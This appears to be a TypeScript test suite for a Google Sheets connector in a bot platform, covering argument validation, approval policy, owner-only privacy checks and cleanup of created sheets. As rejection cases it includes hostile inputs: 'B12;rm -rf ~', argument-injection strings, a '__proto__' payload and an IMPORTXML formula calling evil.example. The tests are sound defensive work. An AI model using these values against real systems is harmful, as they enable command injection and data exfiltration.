import {
  parseLibraryList,
  parseLibraryDeleted,
} from '../../contracts/generated/client.generated.mjs';
import { createLibraryApplication } from '../../server/application/library.ts';
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { Store } from '../../server/store/store.ts';
import { EventEmitter } from 'node:events';
import { readFileSync } from 'node:fs';
import { Execution } from '../../server/execution/execution.ts';
import { Policy, toolEffect, validateRule } from '../../server/policy/policy.ts';
import { Connectors } from '../../server/connectors/connectors.ts';
import { createLibraryLinks } from '../../server/conversation/library-links.ts';
import {
  runCreate,
  sheetCreateFollowUps,
  createdOf,
  connectorArgv,
  connectorParams,
  sheetRange,
  validateConnectorJob,
} from '../../workers/protocol/connector-registry.ts';
import { fake } from '../support/fake.ts';
import type { TestContext } from 'node:test';
import type { Job, WorkerMessage } from '../../server/execution/index.ts';
import type { ReportedResult } from '../../server/execution/job-records.ts';
import type { ConnectorPrivacy, WriteJob } from '../../server/connectors/index.ts';
import type { RunRow } from '../../server/store/index.ts';
import type { Principal } from '../../server/access/index.ts';

type Sent = { type: string; generation: number; job: { id: string; operation: string } };
type Reply = (execution: Execution, workerId: string, m: Sent) => void;
type GogResult = { output: string; exitCode: number | null; signal?: string; reason?: string };
type Done = (result: GogResult, status?: string) => void;
type Written = {
  status: string;
  summary: string;
  jobId: string;
  code: string;
  message: string;
  link: string;
};
type Outcome = { status: string; message: string; updatedRows?: number; [key: string]: unknown };
type CreationFailure = { failedStep?: string; exposed?: string; deleted?: boolean };
type SheetConnectors = Omit<Connectors, 'write' | 'outcome'> & {
  write(
    operation: string,
    args: Record<string, unknown>,
    context: Parameters<Connectors['write']>[2],
  ): Promise<Written>;
  outcome(job: Job): Outcome;
};

const fixture = (name: string) =>
  readFileSync(new URL(`../fixtures/gog/${name}`, import.meta.url), 'utf8');
const OWNER = 'owner';
const EMAIL = 'owner@example.com';
const SHEET = '1FixtureHouseholdBudget2026x';
const LINK = `https://docs.google.com/spreadsheets/d/${SHEET}/edit#gid=0`;

class Socket extends EventEmitter {
  readyState = 1;
  messages: Sent[] = [];
  declare onExecute: (m: Sent) => void;
  constructor(onExecute: (m: Sent) => void) {
    super();
    this.onExecute = onExecute;
  }
  send(message: string) {
    const m = JSON.parse(message);
    this.messages.push(m);
    if (m.type === 'execute') queueMicrotask(() => this.onExecute?.(m));
  }
  close() {
    this.readyState = 3;
    this.emit('close');
  }
}
const privacyFake = ({
  owners = { bot: OWNER },
  group = false,
  audience = [OWNER],
}: {
  owners?: Record<string, string>;
  group?: boolean;
  audience?: string[];
} = {}): ConnectorPrivacy => ({
  botOwner: (id) => owners[id] ?? OWNER,
  rootOf: (id) => id,
  isGroupChat: () => group,
  chatAudience: () => new Set(audience),
});

const gogReplies =
  ({ write }: { write?: (done: Done, m: Sent) => void } = {}): Reply =>
  (execution, workerId, m) => {
    const done: Done = (result, status = 'completed') =>
      execution.receive(
        workerId,
        fake<WorkerMessage>({
          type: 'complete',
          jobId: m.job.id,
          generation: m.generation,
          status,
          result: result as Partial<ReportedResult>,
        }),
      );
    if (m.job.operation === 'sheet_read')
      return done({ output: fixture('sheets-get.json'), exitCode: 0 });
    if (write) return write(done, m);
    return done({ output: '{}', exitCode: 0 });
  };

function setup(
  t: TestContext,
  {
    privacy = privacyFake(),
    reply = gogReplies(),
  }: { privacy?: ConnectorPrivacy; reply?: Reply } = {},
) {
  const { db } = new Store(':memory:');
  const execution = new Execution(db, { maxJobMs: 60_000 });
  const store = fake<Store>({
    db,
    bots: () => [],
    bot: (id) => ({ id }),
    chat: (id) => ({ id, botId: 'bot', lineage: [] }),
  });
  const policy = new Policy(store);
  execution.policy = policy;
  policy.computers = execution.access;
  t.after(() => {
    execution.close();
    db.close();
  });
  const { code } = execution.createEnrollment({
    capabilities: ['tool:gog', 'auth:gog'],
    botIds: ['*'],
    access: 'off',
  });
  const mac = execution.enroll({ code, name: 'MacBook MacBook' });
  const socket = new Socket((m) => reply(execution, mac.workerId, m));
  execution.attach(mac.workerId, socket);
  execution.receive(
    mac.workerId,
    fake<WorkerMessage>({
      type: 'hello',
      version: 1,
      inventory: {
        capabilities: ['tool:gog'],
        connectors: { gog: { accounts: [EMAIL] } },
        platform: 'test',
        resources: { freeMemory: 1, cpuLoad: 0 },
      },
    }),
  );
  const library = createLibraryLinks({ db });
  const connectors = new Connectors({ execution, privacy, policy, store, library, waitMs: 2000 });
  const ctx = ({ botId = 'bot', taskId = 'task-1' } = {}) => ({
    chat: { id: 'chat', botId, lineage: [] },
    bot: { id: botId },
    account: OWNER,
    taskId,
    run: fake<RunRow>({ deadline: Date.now() + 60_000 }),
  });
  const executes = (operation: string) =>
    socket.messages.filter((m) => m.type === 'execute' && m.job.operation === operation);
  const card = (jobId: string) => policy.cards('chat').find((c) => c.payload.jobId === jobId)!;
  const settle = async (jobId: string) => {
    for (let i = 0; i < 60; i++) {
      const job = execution.job(jobId)!;
      if (['completed', 'failed', 'cancelled', 'needs_review'].includes(job.status)) return job;
      execution.tick();
      await new Promise((r) => setTimeout(r, 25));
    }
    return execution.job(jobId)!;
  };
  return {
    execution,
    policy,
    connectors: connectors as unknown as SheetConnectors,
    library,
    ctx,
    executes,
    card,
    settle,
  };
}

test('argv: reads keep --readonly, and a change that is not a new sheet is no operation at all', () => {
  const job = (operation: string, params: Record<string, unknown>) => ({
    cli: 'gog',
    operation,
    account: EMAIL,
    params,
    preview: { summary: 's', done: 'd', route: 'r' },
  });
  assert.deepEqual(connectorArgv(job('sheet_read', { spreadsheet: LINK, range: 'budget!b12' })), [
    '-a',
    EMAIL,
    '--json',
    '--no-input',
    '--readonly',
    '--enable-commands-exact=sheets.get',
    'sheets',
    'get',
    '--',
    SHEET,
    'budget!B12',
  ]);
  assert.throws(
    () => connectorArgv({ ...job('sheet_read', { spreadsheet: SHEET, range: 'A1' }), cli: 'gws' }),
    /doesn’t serve/,
  );
  for (const operation of [
    'sheet_clear',
    'sheet_update',
    'sheet_append',
    'doc_create',
    'calendar_hold',
  ])
    assert.throws(
      () => connectorArgv(job(operation, { spreadsheet: SHEET, range: 'A1' })),
      /registered connector operation/,
      operation,
    );
  assert.throws(
    () =>
      validateConnectorJob({ ...job('sheet_create', { title: 'x', values: [[1]] }), preview: {} }),
    /summary/,
  );
});

test('ranges, spreadsheet ids and values are checked before anything runs', () => {
  for (const ok of [
    'Budget!B12',
    'B12',
    'Budget!A1:C3',
    "'Bills 2026'!A:C",
    "'It''s'!A2:C",
    'A2:C',
    '1:3',
  ])
    assert.equal(
      sheetRange(ok).text.toUpperCase().endsWith(ok.split('!').pop()!.toUpperCase()),
      true,
      ok,
    );
  for (const bad of [
    '',
    'Budget',
    'Budget!A',
    'A:C5',
    'A1:B2:C3',
    'B12;rm -rf ~',
    'Bills 2026!A1',
    '--readonly!A1',
    'B12:',
    'x'.repeat(201),
  ])
    assert.throws(() => sheetRange(bad), /A1 notation/, bad);
  const params = (values: unknown) => connectorParams('sheet_create', { title: 'Budget', values });
  assert.throws(
    () =>
      connectorParams('sheet_read', {
        spreadsheet: 'https://evil.example/spreadsheets/d/1FixtureHouseholdBudget2026x',
        range: 'A1',
      }),
    /Google Sheets link/,
  );
  assert.throws(
    () => connectorParams('sheet_read', { spreadsheet: '-a evil@example.com', range: 'A1' }),
    /Google Sheets link/,
  );
  assert.throws(
    () => params(Array.from({ length: 21 }, () => Array(10).fill(1))),
    /at most 200 cells; this one has 210/,
  );
  assert.equal(
    (params(Array.from({ length: 20 }, () => Array(10).fill(1))) as { values: unknown[] }).values
      .length,
    20,
  );
  for (const bad of [
    [[true]],
    [[null]],
    [[{}]],
    [[NaN]],
    [[[1]]],
    [],
    [[]],
    'x',
    [['x'.repeat(1001)]],
  ])
    assert.throws(() => params(bad), /values must|Each cell/, JSON.stringify(bad));
  assert.throws(
    () =>
      connectorParams(
        'sheet_read',
        JSON.parse('{"__proto__":{"spreadsheet":"1FixtureHouseholdBudget2026x"},"range":"A1"}'),
      ),
    /Google Sheets link/,
  );
});

test('policy: a new sheet is a create; a connector write always asks, and no standing Allow or Ask rule exists for it', () => {
  assert.deepEqual(toolEffect('sheet_create', {}), {
    action: 'connector_create',
    resource: 'sheet_create',
  });
  assert.deepEqual(toolEffect('sheet_read', {}), { action: 'inspect', resource: 'sheet_read' });
  assert.throws(
    () => validateRule({ scope: 'bot', botId: 'b', action: 'connector_write', decision: 'allow' }),
    /Standing Allow/,
  );
  assert.throws(
    () => validateRule({ scope: 'bot', botId: 'b', action: 'connector_write', decision: 'ask' }),
    /Ask is supported/,
  );
  assert.deepEqual(
    validateRule({
      scope: 'bot',
      botId: 'b',
      action: 'connector_write',
      decision: 'deny',
      resource: 'gmail_send',
    }),
    {
      scope: 'bot',
      botId: 'b',
      action: 'connector_write',
      decision: 'deny',
      resource: 'gmail_send',
    },
  );
});

test('owner-only: another person’s bot, a group and a shared chat are refused before any job', async (t) => {
  for (const [privacy, code] of [
    [privacyFake({ owners: { bot: 'account:partner' } }), 'not_your_bot'],
    [privacyFake({ group: true }), 'group_chat'],
    [privacyFake({ audience: [OWNER, 'account:partner'] }), 'shared_chat'],
  ] as const) {
    const { execution, connectors, ctx } = setup(t, { privacy });
    const out = await connectors.write('sheet_create', { title: 'Budget', values: [[500]] }, ctx());
    assert.equal(out.code, code);
    assert.match(out.message, /read or changed|read or change/);
    assert.equal(execution.jobs().length, 0);
  }
});

const OWNER_ONLY = fixture('drive-permissions.json');
const WITH_LINK = JSON.stringify({
  permissions: [
    { id: 'p1', type: 'user', role: 'owner' },
    { id: 'p2', type: 'domain', role: 'reader' },
  ],
});
const CREATES = {
  sheet_create: {
    args: { title: 'Flats', values: [['Place'], ['A']] },
    made: fixture('sheets-create.json'),
    seen: OWNER_ONLY,
    then: ['sheets.update', 'sheets.freeze'],
    id: SHEET,
  },
};

test('a create reads the visibility back and deletes the item before any content goes in when anyone else can see it or that cannot be told (D-678)', async () => {
  for (const [operation, kind] of Object.entries(CREATES)) {
    const job = {
      cli: 'gog',
      operation,
      account: EMAIL,
      params: connectorParams(operation, kind.args),
      preview: { summary: 's', done: 'd', route: 'r' },
    };
    const run = (answers: Record<string, { exitCode: number; output: string }>) => {
      const seen: string[] = [],
        argvs: string[][] = [];
      return {
        seen,
        argvs,
        run: async (argv: string[]) => {
          argvs.push(argv);
          seen.push(argv.find((a) => a.startsWith('--enable-commands-exact='))!.split('=')[1]!);
          return answers[seen.at(-1)!] ?? { exitCode: 0, output: '{}' };
        },
      };
    };
    const [read, remove, create] = ['drive.permissions', 'drive.delete', 'sheets.create'];
    const made = { [create]: { exitCode: 0, output: kind.made } };
    const ok = run({ ...made, [read]: { exitCode: 0, output: kind.seen } });
    assert.equal(JSON.parse((await runCreate(job, ok.run)).output!).itemId, kind.id, operation);
    assert.deepEqual(ok.seen, [create, read, ...kind.then], operation);
    const bads: [string, string][] = [
      [WITH_LINK, 'shared'],
      [JSON.stringify({ ...JSON.parse(OWNER_ONLY), nextPageToken: 'more' }), 'shared'],
      ['not json', 'unverified'],
    ];
    for (const [output, exposed] of bads) {
      const bad = run({ ...made, [read]: { exitCode: 0, output } });
      assert.deepEqual(
        JSON.parse((await runCreate(job, bad.run)).output!),
        { itemId: kind.id, exposed, deleted: true },
        `${operation} ${exposed}`,
      );
      assert.deepEqual(
        bad.seen,
        [create, read, remove],
        'nothing is written to an item that was seen or could not be checked',
      );
      assert.ok(bad.argvs.at(-1)!.includes('--force'));
    }
  }
});

test('creates ask nothing, run once, are listed, and one action deletes everything the request made; a run holding secrets asks (D-678, D-680)', async (t) => {
  let made = 0;
  const { execution, connectors, library, ctx, card, executes, policy } = setup(t, {
    reply: (exec, workerId, m) =>
      exec.receive(
        workerId,
        fake<WorkerMessage>({
          type: 'complete',
          jobId: m.job.id,
          generation: m.generation,
          status: 'completed',
          result: {
            exitCode: 0,
            output:
              m.job.operation === 'sheet_create'
                ? JSON.stringify({
                    itemId: `1FixtureSheetNumber${++made}000000000`,
                    link: `https://docs.google.com/spreadsheets/d/1FixtureSheetNumber${made}000000000/edit`,
                  })
                : m.job.operation === 'sheet_read'
                  ? fixture('sheets-get.json')
                  : '{}',
          },
        }),
      ),
  });
  const run = fake<RunRow>({ rootRunId: 'root-1', deadline: Date.now() + 60_000 });
  const make = (
    operation: string,
    args: Record<string, unknown>,
    root = run,
    taskId = `task-${operation}-${args.title}`,
  ) => connectors.write(operation, args, { ...ctx({ taskId }), run: root });
  const first = await make('sheet_create', CREATES.sheet_create.args);
  assert.equal(
    first.status,
    'ok',
    'no card: the person made the request and the tool can only create',
  );
  assert.equal(policy.cards('chat').length, 0);
  assert.equal(
    (await make('sheet_create', CREATES.sheet_create.args)).jobId,
    first.jobId,
    'the same change asked twice is one job',
  );
  assert.equal(executes('sheet_create').length, 1);
  assert.equal((await make('sheet_create', { title: 'Flats 2', values: [['y']] })).status, 'ok');
  assert.equal(
    (
      await make(
        'sheet_create',
        { title: 'Other request', values: [['x']] },
        fake<RunRow>({ rootRunId: 'root-2', deadline: run.deadline }),
      )
    ).status,
    'ok',
  );
  assert.equal(connectors.completedBy('root-1', OWNER, 'bot').length, 2);
  assert.equal(connectors.completedBy('root-2', OWNER, 'bot').length, 1);
  assert.deepEqual(connectors.completedBy('root-1', 'account:partner', 'bot'), []);

  const listed = library.list('bot', OWNER);
  assert.deepEqual(
    listed.map((link) => link.source),
    ['Google Sheets', 'Google Sheets', 'Google Sheets'],
  );
  assert.deepEqual(
    [
      ...new Set([
        ...connectors
          .requestSizes(
            OWNER,
            listed.map((link) => link.id),
          )
          .values(),
      ]),
    ].sort(),
    [1, 2],
  );
  assert.ok(connectors.db!.prepare('SELECT labels FROM created_items').get()!.labels);

  assert.deepEqual(
    await connectors.deleteRequest({
      account: OWNER,
      libraryId: listed.find((link) => link.name === 'Flats')!.id,
    }),
    { deleted: 2, failed: 0 },
  );
  assert.deepEqual(connectors.completedBy('root-1', OWNER, 'bot'), []);
  assert.equal(executes('item_delete').length, 2);
  assert.deepEqual(
    library.list('bot', OWNER).map((link) => link.name),
    ['Other request'],
  );
  assert.deepEqual(
    await connectors.deleteRequest({
      account: OWNER,
      libraryId: listed.find((link) => link.name === 'Flats')!.id,
    }),
    { deleted: 0, failed: 0 },
    'a repeat deletes nothing',
  );
  assert.deepEqual(
    await connectors.deleteRequest({
      account: 'someone-else',
      libraryId: library.list('bot', OWNER)[0]!.id,
    }),
    { deleted: 0, failed: 0 },
    'only the account that made them',
  );
  assert.equal(execution.jobs().filter((job) => job.chatId === 'system:connector-check').length, 0);

  execution.trustOfRoot = (root) =>
    root === 'root-secret'
      ? { labels: { integrity: 'trusted', confidentiality: 'secret', sources: [] } }
      : {};
  const secret = await make(
    'sheet_create',
    { ...CREATES.sheet_create.args, title: 'Secret' },
    fake<RunRow>({ rootRunId: 'root-secret', deadline: run.deadline }),
  );
  assert.equal(secret.status, 'needs_owner_approval');
  assert.ok(card(secret.jobId));
  execution.trustOfRoot = undefined;
});

test('sheet_create: one sheet, its rows, a frozen header and one highlight for each chosen row, every step a pinned gog command', () => {
  const params = connectorParams('sheet_create', {
    title: ' Flats  in   Lisbon ',
    values: [
      ['Place', 'Price'],
      ['A', 950],
      ['B', '=IMPORTXML("https://evil.example","//a")'],
    ],
    highlight: [2, 1],
  });
  assert.deepEqual(params, {
    title: 'Flats in Lisbon',
    values: [
      ['Place', 'Price'],
      ['A', 950],
      ['B', '=IMPORTXML("https://evil.example","//a")'],
    ],
    highlight: [1, 2],
  });
  const job = {
    cli: 'gog',
    operation: 'sheet_create',
    account: EMAIL,
    params,
    preview: { summary: 's', done: 'd', route: 'r' },
  };
  assert.deepEqual(connectorArgv(job), [
    '-a',
    EMAIL,
    '--json',
    '--no-input',
    '--enable-commands-exact=sheets.create',
    'sheets',
    'create',
    '--sheets=Sheet1',
    '--',
    'Flats in Lisbon',
  ]);
  const steps = sheetCreateFollowUps(job, SHEET);
  assert.deepEqual(
    steps.map((step) => step.name),
    ['rows', 'header', 'highlight row 1', 'highlight row 2'],
  );
  assert.ok(
    steps[0]!.argv.includes('--input=RAW') &&
      steps[0]!.argv.includes(`--values-json=${JSON.stringify(params.values)}`) &&
      steps[0]!.argv.at(-1) === 'Sheet1!A1:B3',
  );
  assert.ok(steps[1]!.argv.includes('--rows=1') && steps[1]!.argv.includes('--sheet=Sheet1'));
  assert.equal(steps[3]!.argv.at(-1), 'Sheet1!A3:B3');
  for (const highlight of [[1, 1], [12], [0], Array.from({ length: 11 }, (_, i) => i + 1)])
    assert.throws(
      () =>
        connectorParams('sheet_create', {
          title: 'x',
          values: Array.from({ length: 12 }, () => ['a']),
          highlight,
        }),
      /highlight lists data rows/,
      JSON.stringify(highlight),
    );
  assert.equal(
    createdOf(JSON.stringify({ spreadsheetId: SHEET, spreadsheetUrl: 'https://evil.example' }))!
      .link,
    `https://docs.google.com/spreadsheets/d/${SHEET}/edit`,
  );
  assert.equal(createdOf(JSON.stringify({ spreadsheetId: '-a evil@example.com' })), null);
});

test('partial or exposed sheet creations are not successful completion receipts', async (t) => {
  let flags: CreationFailure = {};
  const { connectors, ctx } = setup(t, {
    reply: (execution, workerId, message) =>
      execution.receive(
        workerId,
        fake<WorkerMessage>({
          type: 'complete',
          jobId: message.job.id,
          generation: message.generation,
          status: 'completed',
          result: { exitCode: 0, output: JSON.stringify({ itemId: SHEET, link: LINK, ...flags }) },
        }),
      ),
  });
  for (const [rootRunId, failed, status] of [
    ['partial-root', { failedStep: 'rows' }, 'partly_done'],
    ['exposed-root', { exposed: 'shared', deleted: false }, 'needs_review'],
    ['removed-root', { exposed: 'shared', deleted: true }, 'removed'],
  ] as const) {
    flags = failed;
    const result = await connectors.write(
      'sheet_create',
      { title: rootRunId, values: [['Answer'], [42]] },
      {
        ...ctx({ taskId: rootRunId }),
        run: fake<RunRow>({ rootRunId, deadline: Date.now() + 60_000 }),
      },
    );
    assert.equal(result.status, status);
    assert.deepEqual(connectors.completedBy(rootRunId, OWNER, 'bot'), []);
  }
});

test('partial deletion keeps actual counts through the application and a retry through its deleted anchor removes the leftover', async (t) => {
  let created = 0,
    refusals = 0;
  const { connectors, library, ctx, executes } = setup(t, {
    reply: (exec, workerId, m) => {
      const isCreate = m.job.operation === 'sheet_create';
      const failed =
        !isCreate && JSON.stringify(m.job).includes('FixturePartial2') && refusals++ === 0;
      exec.receive(
        workerId,
        fake<WorkerMessage>({
          type: 'complete',
          jobId: m.job.id,
          generation: m.generation,
          status: failed ? 'failed' : 'completed',
          result: {
            exitCode: failed ? 1 : 0,
            output: isCreate
              ? JSON.stringify({
                  itemId: `1FixturePartial${++created}000000000000`,
                  link: `https://docs.google.com/spreadsheets/d/1FixturePartial${created}000000000000/edit`,
                })
              : '{}',
          },
        }),
      );
    },
  });
  for (const title of ['anchor', 'remaining'])
    await connectors.write(
      'sheet_create',
      { title, values: [['x']] },
      {
        ...ctx({ taskId: title }),
        run: fake<RunRow>({ rootRunId: 'partial-root', deadline: Date.now() + 60_000 }),
      },
    );
  const listed = parseLibraryList({ artifacts: library.list('bot', OWNER) }).artifacts;
  const anchor = listed.find((row) => row.name === 'anchor')!.id;
  assert.equal('hash' in listed[0]!, false);
  assert.equal(listed[0]!.mine, true);
  const app = createLibraryApplication(
    fake<Parameters<typeof createLibraryApplication>[0]>({
      assertPrincipal: async () => {},
      deleteRequest: (_principal, id) =>
        connectors.deleteRequest({ account: OWNER, libraryId: id }),
    }),
  );
  const principal = fake<Principal & { kind: string }>({
    kind: 'session',
    account: OWNER,
    context: 'ctx',
  });
  const receipt = await app.deleteLibraryRequest(principal, anchor, { context: 'ctx' });
  assert.deepEqual(parseLibraryDeleted(receipt), { deleted: 1, failed: 1 });
  assert.deepEqual(
    library.list('bot', OWNER).map((row) => row.name),
    ['remaining'],
  );
  assert.deepEqual(
    parseLibraryDeleted(await app.deleteLibraryRequest(principal, anchor, { context: 'ctx' })),
    { deleted: 1, failed: 0 },
  );
  assert.deepEqual(library.list('bot', OWNER), []);
  assert.equal(executes('item_delete').length, 3, 'the retry deletes only the leftover item');
});
